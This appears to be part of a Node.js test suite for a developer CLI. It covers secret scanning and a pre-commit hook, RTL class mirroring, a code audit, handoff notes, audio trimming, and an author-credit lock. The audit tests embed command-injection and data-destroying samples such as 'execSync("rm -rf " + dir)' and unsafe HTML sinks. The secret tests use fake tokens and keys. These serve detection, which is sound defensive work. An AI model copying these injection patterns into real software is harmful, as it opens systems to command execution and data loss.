  assert.ok(!r.out.includes(FAKE.payment));
  const old = g.findings.find((f) => f.file === 'src/old.js' && f.rule === 'openai-api-key');
  assert.equal(old.severity, 'warning');
  assert.equal(g.summary.critical, 0);
  assert.equal(r.code, 0, 'removing a secret must not fail the commit');
  // now add a new secret on a new line → blocks
  put(dir, 'src/config.js', `export const a = 1;\nexport const key = process.env.PAY_KEY;\nexport const k2 = "${FAKE.payment}";\n`);
  const r2 = json(['guard'], dir);
  const added = r2.data.results[0].findings.find((f) => f.rule === 'payment-secret-key');
  assert.equal(added.severity, 'critical');
  assert.equal(added.line, 3);
  assert.equal(r2.code, 1);
});

test('guard --staged scans the index, not the working tree', { skip: !HAS_GIT }, () => {
  const dir = tmp('staged');
  git(dir, 'init', '-q');
  put(dir, '.gitignore', '.env*\n*.pem\n*.key\nservice-account*.json\n');
  put(dir, 'a.js', 'export const a = 1;\n');
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'init');
  put(dir, 'a.js', `export const a = "${FAKE.payment}";\n`);
  git(dir, 'add', 'a.js');
  put(dir, 'a.js', 'export const a = process.env.KEY;\n'); // fixed in tree, still staged
  const staged = json(['guard', '--staged'], dir);
  assert.equal(staged.data.results[0].mode, 'git-staged');
  assert.equal(staged.code, 1);
  assert.equal(staged.data.results[0].findings.find((f) => f.severity === 'critical').rule, 'payment-secret-key');
  assert.equal(json(['guard'], dir).code, 0);
});

test('guard: .env / key files must be gitignored; tracked ones block', { skip: !HAS_GIT }, () => {
  const dir = tmp('envcheck');
  git(dir, 'init', '-q');
  put(dir, 'a.js', 'export const a = 1;\n');
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'init');
  put(dir, '.env', 'A=1\n');
  put(dir, '.env.example', 'A=\n');
  put(dir, 'certs/server.key', 'x');
  const r1 = json(['guard'], dir).data.results[0];
  const by = (rule) => r1.findings.filter((f) => f.rule === rule).map((f) => f.file).sort();
  assert.deepEqual(by('sensitive-file-not-ignored'), ['.env', 'certs/server.key']);
  assert.ok(r1.findings.some((f) => f.rule === 'gitignore-gaps'));
  git(dir, 'add', '.env');
  const r2 = json(['guard'], dir);
  const tracked = r2.data.results[0].findings.find((f) => f.rule === 'sensitive-file-tracked');
  assert.equal(tracked.file, '.env');
  assert.equal(tracked.severity, 'critical');
  assert.equal(r2.code, 1);
  git(dir, 'rm', '-q', '--cached', '.env');
  put(dir, '.gitignore', '.env*\n!.env.example\n*.pem\n*.key\nservice-account*.json\n');
  const r3 = json(['guard'], dir).data.results[0];
  assert.ok(!r3.findings.some((f) => /^sensitive-file|gitignore-gaps/.test(f.rule)), JSON.stringify(r3.findings));
});

test('new secret patterns: Bearer header, AWS secret key, npm token, service-account key', () => {
  const ids = (line) => scanSecretsInLine(line).map((h) => h.rule);
  const bearer = 'Zk8pQ2mN7wL4' + 'xR5tY9uI3oP6aS1d';
  assert.deepEqual(ids(`headers: { Authorization: "Bearer ${bearer}" }`), ['bearer-token']);
  assert.deepEqual(ids('Authorization: `Bearer ${token}`'), []);
  assert.deepEqual(ids(`aws_secret_access_key = ${'wJalrXUtnFEMI/K7MDENG/bPxRfiCY' + 'EXAMPLEKEY'}`), ['aws-secret-key']);
  assert.deepEqual(ids(`//registry.npmjs.org/:_authToken=npm_${'a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8'}`), ['npm-token']);
  assert.deepEqual(ids('//registry.npmjs.org/:_authToken=${NPM_TOKEN}'), []);
  assert.deepEqual(ids(`  "private_key_id": "${'0123456789abcdef'.repeat(2) + '01234567'}",`), ['gcp-service-account']);
  assert.deepEqual(ids('"private_key": "-----BEGIN PRIVATE KEY-----\\nMIIE"'), ['private-key']);
});

test('--install-hook installs an idempotent pre-commit hook that really blocks leaking commits', { skip: !HAS_GIT }, () => {
  const dir = tmp('hook');
  git(dir, 'init', '-q');
  put(dir, '.gitignore', '.env*\n*.pem\n*.key\nservice-account*.json\n');
  put(dir, '.git/hooks/pre-commit', '#!/bin/sh\necho existing-hook\n');
  const r = json(['--install-hook'], dir);
  assert.equal(r.code, 0);
  const hookPath = join(dir, '.git/hooks/pre-commit');
  const hook = readFileSync(hookPath, 'utf8');
  assert.match(hook, /^#!\/bin\/sh\necho existing-hook\n# >>> ai-shield >>>/);
  assert.match(hook, /guard --staged/);
  accessSync(hookPath, FS.X_OK);
  assert.equal(json(['--install-hook'], dir).data.results[0].status, 'unchanged');
  assert.equal(readFileSync(hookPath, 'utf8').split('# >>> ai-shield >>>').length - 1, 1);
  // a real commit with a secret is rejected, a clean one goes through
  const env = { ...process.env, PATH: `${dirname(process.execPath)}:/usr/bin:/bin` };
  const commit = (msg) => spawnSync('git', ['-c', 'user.email=t@example.invalid', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', 'commit', '-qm', msg], { cwd: dir, encoding: 'utf8', env });
  put(dir, 'pay.js', `export const k = "${FAKE.payment}";\n`);
  git(dir, 'add', 'pay.js');
  const bad = commit('leak');
  assert.notEqual(bad.status, 0, 'commit with a secret must be blocked');
  assert.ok(!`${bad.stdout}${bad.stderr}`.includes(FAKE.payment), 'hook output leaked the secret');
  put(dir, 'pay.js', 'export const k = process.env.PAY_KEY;\n');
  git(dir, 'add', 'pay.js');
  assert.equal(commit('clean').status, 0);
  const printed = cli(['--print-hook', '--strict'], dir);
  assert.equal(printed.code, 0);
  assert.match(printed.out, /^#!\/bin\/sh\n# >>> ai-shield >>>[\s\S]*guard --staged --strict/);
  assert.equal(json(['--install-hook'], tmp('nohook')).code, 2);
});

// ---------------------------------------------------------------- rtl v1.1
test('rtl mirrors: space-x / divide-x reverse, translate-x negation; symmetric utilities untouched', () => {
  const toks = (str) => str.split(' ').map((tok, i) => ({ tok, start: i * 100, end: i * 100 + tok.length }));
  const m = (str) => mirrorTokens(toks(str)).map((x) => x.mirror);
  assert.deepEqual(m('flex space-x-4 md:space-x-6'), ['rtl:space-x-reverse']);
  assert.deepEqual(m('divide-x divide-x-2'), ['rtl:divide-x-reverse']);
  assert.deepEqual(m('divide-x'), ['rtl:divide-x-reverse']);
  assert.deepEqual(m('space-x-4 rtl:space-x-reverse'), []);
  assert.deepEqual(m('-translate-x-1/2'), ['rtl:translate-x-1/2']);
  assert.deepEqual(m('md:translate-x-4'), ['rtl:md:-translate-x-4']);
  assert.deepEqual(m('translate-x-0 inset-x-0 scroll-mx-4 scroll-px-2 mx-auto px-4'), []);
  assert.deepEqual(m('translate-x-4 rtl:-translate-x-4'), []);
  for (const [from, to] of Object.entries({ 'border-l': 'border-s', 'border-l-4': 'border-s-4', 'scroll-ml-4': 'scroll-ms-4', 'scroll-pr-2': 'scroll-pe-2' })) assert.equal(convertToken(from), to, from);
  for (const keep of ['inset-x-0', 'scroll-mx-4', 'scroll-px-2', 'space-x-4', 'translate-x-2']) assert.equal(convertToken(keep), null, keep);
});

test('rtl --fix: mirrors, lang="ar", and JS/TS hard-coded directions left for manual review', () => {
  const dir = tmp('rtl11');
  put(dir, 'index.html', '<html dir="rtl"><body class="flex space-x-4 border-l left-1/2 -translate-x-1/2 inset-x-0"></body></html>\n');
  put(dir, 'src/Box.tsx', 'const styles = { marginLeft: 8, textAlign: "left" };\nexport function Box(el) {\n  el.style.left = "4px";\n  return <div style={{ paddingRight: 4 }} className="divide-x" />;\n}\n');
  const before = json(['rtl'], dir).data.results[0];
  assert.ok(before.findings.some((f) => f.rule === 'missing-lang' && f.severity === 'warning'));
  const review = before.manualReview.map((x) => `${x.file}:${x.line}`);
  assert.deepEqual([...new Set(review)].sort(), ['src/Box.tsx:1', 'src/Box.tsx:3']);
  assert.ok(!before.manualReview.some((x) => x.line === 4), 'style={{}} is auto-fixed, not manual');
  json(['rtl', '--fix'], dir);
  const html = readFileSync(join(dir, 'index.html'), 'utf8');
  assert.match(html, /<html lang="ar" dir="rtl">/);
  assert.ok(!/<html\s*<html/i.test(html), html); // the tag name is never repeated
  assert.match(html, /class="flex space-x-4 rtl:space-x-reverse border-s start-1\/2 -translate-x-1\/2 rtl:translate-x-1\/2 inset-x-0"/);
  const tsx = readFileSync(join(dir, 'src/Box.tsx'), 'utf8');
  assert.match(tsx, /const styles = \{ marginLeft: 8, textAlign: "left" \};/); // untouched — manual review
  assert.match(tsx, /el\.style\.left = "4px";/);
  assert.match(tsx, /style=\{\{ paddingInlineEnd: 4 \}\} className="divide-x rtl:divide-x-reverse"/);
  const after = json(['rtl', '--fix'], dir).data.results[0];
  assert.equal(after.physicalCount, 0, 'second --fix run is a no-op');
  assert.equal(after.manualReview.length, before.manualReview.length); // still listed, never auto-rewritten
});

// ---------------------------------------------------------------- audit v1.1
test('audit flags eval, shell injection, unsafe HTML and open CORS (not in strings/comments)', () => {
  const src = [
    'const r = eval(input);', //1
    'const f = new Function("a", body);', //2
    'exec(`git log ${branch}`);', //3
    'execSync("rm -rf " + dir);', //4
    'el.innerHTML = userHtml;', //5
    'el.innerHTML = "<b>static</b>";', //6
    'const C = () => <div dangerouslySetInnerHTML={{ __html: post.body }} />;', //7
    'app.use(cors());', //8
    'res.setHeader("Access-Control-Allow-Origin", "*");', //9
    '// eval(x) in a comment', //10
    'const doc = "call eval(x) carefully";', //11
    'spawn("ls", ["-la", dir]);', //12
  ].join('\n');
  const got = new Set(auditSource(src, 'a.jsx').map((f) => `${f.rule}:${f.line}`));
  for (const need of ['eval:1', 'eval:2', 'shell-injection:3', 'shell-injection:4', 'unsafe-html:5', 'unsafe-html:7', 'open-cors:8', 'open-cors:9']) assert.ok(got.has(need), `${need} missing: ${[...got]}`);
  for (const no of ['unsafe-html:6', 'eval:10', 'eval:11', 'shell-injection:12']) assert.ok(!got.has(no), `${no} is a false positive`);
  const py = 'import os, subprocess\nos.system(f"convert {name}")\nsubprocess.run(cmd, shell=True)\napp.add_middleware(CORSMiddleware, allow_origins=["*"])\n';
  const pg = new Set(auditSource(py, 'x.py').map((f) => `${f.rule}:${f.line}`));
  for (const need of ['shell-injection:2', 'shell-injection:3', 'open-cors:4']) assert.ok(pg.has(need), `${need} missing: ${[...pg]}`);
});

test('readiness is capped below 90 when guard fails; exceptions are reported', () => {
  const dir = tmp('gate');
  put(dir, 'src/clean.js', 'const KW = /x/g;\nexport function scan(t) {\n  let m;\n  const out = [];\n  for (const s of t) {\n    while ((m = KW.exec(s))) out.push(m.index);\n  }\n  return out;\n}\n');
  const clean = json(['audit'], dir).data.results[0];
  assert.equal(clean.score, 100);
  assert.equal(clean.guardGate.applied, false);
  const ex = Object.fromEntries(clean.exceptions.map((x) => [x.id, x.count]));
  assert.ok(ex['constant-receiver'] >= 1, JSON.stringify(clean.exceptions));
  assert.ok(!clean.findings.some((f) => f.rule === 'query-in-loop'));
  put(dir, 'src/keys.js', `export const k = "${FAKE.payment}";\n`);
  const d = json([], dir);
  const audit = d.data.results[1];
  assert.equal(audit.codeScore, 100);
  assert.equal(audit.score, 89);
  assert.equal(audit.guardGate.applied, true);
  assert.match(audit.verdict, /blocked by guard/);
  assert.equal(d.code, 1);
  assert.equal(json(['audit'], dir).data.results[0].score, 89, 'audit alone also checks guard');
});

// ---------------------------------------------------------------- pack v1.1
test('pack never duplicates --decision / --error across runs (case, spacing, punctuation)', () => {
  const dir = tmp('pack-dedupe');
  put(dir, 'src/a.js', 'export const a = 1;\n');
  json(['pack', '--decision', 'Use Moyasar for payments', '--error', 'Fixed CSRF on /login', '--next', 'Ship checkout'], dir);
  json(['pack', '--decision', 'use moyasar for payments.', '--decision', 'Use   Moyasar for payments', '--error', 'fixed csrf on /login'], dir);
  const r = json(['pack', '--decision', 'RTL first', '--next', 'ship checkout.'], dir);
  const md = readFileSync(join(dir, 'HANDOFF.md'), 'utf8');
  assert.equal((md.match(/moyasar for payments/gi) || []).length, 1, md);
  assert.equal((md.match(/csrf on \/login/gi) || []).length, 1, md);
  assert.match(md, /- Use Moyasar for payments\n- RTL first/);
  assert.match(md, /## Last resolved error\n- Fixed CSRF on \/login\n/);
  assert.match(md, /## Next step\n- Ship checkout\n?$/);
  assert.equal(r.data.results[0].sections.lockedDecisions, 2);
});

test('pack trims auto entries first and keeps the 4 sections + manual entries under 150 lines', () => {
  const dir = tmp('pack-trim');
  for (let i = 0; i < 220; i++) put(dir, `svc${String(i).padStart(3, '0')}/server.key`, 'k');
  const decisions = Array.from({ length: 30 }, (_, i) => `Manual decision ${i + 1}`);
  const r = json(['pack', ...decisions.flatMap((d) => ['--decision', d]), '--next', 'Rotate keys'], dir);
  const md = readFileSync(join(dir, 'HANDOFF.md'), 'utf8');
  const lines = md.split('\n').length - 1;
  assert.ok(lines < 150 && lines >= 140, `lines ${lines}`);
  assert.deepEqual(md.split('\n').filter((l) => l.startsWith('## ')), ['## Sensitive files', '## Locked decisions', '## Last resolved error', '## Next step']);
  for (const d of decisions) assert.ok(md.includes(`- ${d}\n`), `manual "${d}" was trimmed`);
  const t = r.data.results[0].trimmed;
  assert.ok(t.sensitive > 100 && t.decisions === 0, JSON.stringify(t));
  assert.match(md, new RegExp(`…and ${t.sensitive} more trimmed to stay under 150 lines`));
  assert.match(md, /## Next step\n- Rotate keys/);
});

// ---------------------------------------------------------------- shorts v1.1
test('loudnorm helpers: parse measurement and build 2-pass filter', () => {
  const stderr = '[Parsed_loudnorm_0 @ 0x1]\n{\n\t"input_i" : "-23.51",\n\t"input_tp" : "-6.02",\n\t"input_lra" : "1.20",\n\t"input_thresh" : "-33.80",\n\t"output_i" : "-14.0",\n\t"target_offset" : "0.10"\n}\n';
  const m = parseLoudnorm(stderr);
  assert.deepEqual(m, { input_i: -23.51, input_tp: -6.02, input_lra: 1.2, input_thresh: -33.8, target_offset: 0.1 });
  assert.equal(loudnormFilter({ lufs: -14, truePeak: -1.5, lra: 11 }, m), 'loudnorm=I=-14:TP=-1.5:LRA=11:measured_I=-23.51:measured_TP=-6.02:measured_LRA=1.2:measured_thresh=-33.8:offset=0.1:linear=true,aresample=48000');
  assert.equal(loudnormFilter({ lufs: -16, truePeak: -1.5, lra: 11 }), 'loudnorm=I=-16:TP=-1.5:LRA=11,aresample=48000');
  assert.equal(parseLoudnorm('no json here'), null);
});

test('silence settings: short pauses kept, padding protects sentence onsets', () => {
  const sil = [[1.0, 1.4], [3.0, 4.0]]; // 0.4 s breath, 1.0 s pause
  // a 0.4 s breath is below minSilence (silencedetect never reports it), so only the 1 s pause is cut
  assert.deepEqual(speechSegments([sil[1]], 6, { padBefore: 0.25, padAfter: 0.2, minSegment: 0.2, mergeGap: 0.3 }), [[0, 3.2], [3.75, 6]]);
  // without padding the cut lands exactly on the onset
  assert.deepEqual(speechSegments([sil[1]], 6, { padBefore: 0, padAfter: 0, minSegment: 0.2, mergeGap: 0 }), [[0, 3], [4, 6]]);
  // padding that closes the gap merges the runs (no micro-cut)
  assert.deepEqual(speechSegments([[3.0, 3.5]], 6, { padBefore: 0.25, padAfter: 0.2, minSegment: 0.2, mergeGap: 0.3 }), [[0, 6]]);
});

test('shorts --min-silence / --pad / --lufs are applied and echoed', { skip: !HAS_FFMPEG }, () => {
  const dir = tmp('shorts-opts');
  mkdirSync(join(dir, 'raw'));
  const raw = join(dir, 'raw', 'talk.wav');
  const g = spawnSync('ffmpeg', ['-hide_banner', '-loglevel', 'error', '-y', '-f', 'lavfi', '-i', "aevalsrc='if(lt(t,1),0.4*sin(2*PI*300*t),if(lt(t,1.4),0,if(lt(t,3),0.4*sin(2*PI*300*t),if(lt(t,4),0,0.4*sin(2*PI*300*t)))))':s=48000:d=5", raw], { encoding: 'utf8' });
  assert.equal(g.status, 0, g.stderr);
  const hash = sha(raw);
  const a1 = json(['shorts', '--min-silence', '0.6', '--pad', '0.1', '--lufs', '-16'], dir).data.results[0];
  assert.equal(a1.settings.silence.minSilence, 0.6);
  assert.equal(a1.settings.silence.padBefore, 0.1);
  assert.equal(a1.settings.loudness.lufs, -16);
  assert.equal(a1.assets[0].segments.length, 2, JSON.stringify(a1.assets[0].segments)); // 0.4 s breath kept
  assert.ok(a1.assets[0].commands.some((c) => c.includes('loudnorm=I=-16')));
  const a2 = json(['shorts', '--min-silence', '0.3', '--pad', '0'], dir).data.results[0];
  assert.equal(a2.assets[0].segments.length, 3, JSON.stringify(a2.assets[0].segments)); // breath now cut
  assert.equal(sha(raw), hash);
  assert.equal(a1.rawUntouched && a2.rawUntouched, true);
});

// ---------------------------------------------------------------- author credits
function copyPackage() {
  const dir = tmp('credits');
  for (const p of ['bin', 'checks', 'templates', 'package.json', 'LICENSE', 'README.md', 'README.ar.md']) cpSync(join(ROOT, p), join(dir, p), { recursive: true });
  return dir;
}
const edit = (dir, rel, fn) => writeFileSync(join(dir, rel), fn(readFileSync(join(dir, rel), 'utf8')));
const runCopy = (dir, args = ['--version']) => {
  const r = spawnSync(process.execPath, [join(dir, 'bin', 'cli.mjs'), ...args], { cwd: dir, encoding: 'utf8', env: { ...process.env, NO_COLOR: '1' } });
  return { code: r.status, out: r.stdout, err: r.stderr };
};

test('credits: intact package passes and help shows the credit line', () => {
  assert.deepEqual(checkAttribution(ROOT), []);
  const r = cli(['--help'], ROOT);
  assert.equal(r.code, 0);
  assert.ok(r.out.includes(CREDIT));
  const dir = copyPackage();
  assert.equal(runCopy(dir).code, 0);
  rmSync(dir, { recursive: true, force: true });
});

const breaks = {
  'LICENSE copyright changed': (d) => edit(d, 'LICENSE', (s) => s.replace(COPYRIGHT, 'Copyright (c) 2026 someone else')),
  'LICENSE removed': (d) => rmSync(join(d, 'LICENSE')),
  'package.json author removed': (d) => edit(d, 'package.json', (s) => { const p = JSON.parse(s); delete p.author; return JSON.stringify(p, null, 2); }),
  'README.md credit removed': (d) => edit(d, 'README.md', (s) => s.replace(CREDIT, '')),
  'README.ar.md credit changed': (d) => edit(d, 'README.ar.md', (s) => s.replace('Dhari', 'Someone')),
  'credit inside the code changed': (d) => edit(d, 'checks/attribution.mjs', (s) => s.replace("name: 'Dhari (ضاري)'", "name: 'Someone'")),
};
for (const [name, breakIt] of Object.entries(breaks)) {
  test(`credits: ${name} -> every command stops with exit 3`, () => {
    const dir = copyPackage();
    breakIt(dir);
    for (const args of [['--version'], ['--help'], ['guard', '--all'], ['audit', '--json']]) {
      const r = runCopy(dir, args);
      assert.equal(r.code, 3, `${args.join(' ')}: ${r.out}${r.err}`);
      assert.match(r.err, /author credits were removed or changed/);
    }
    rmSync(dir, { recursive: true, force: true });
  });
}
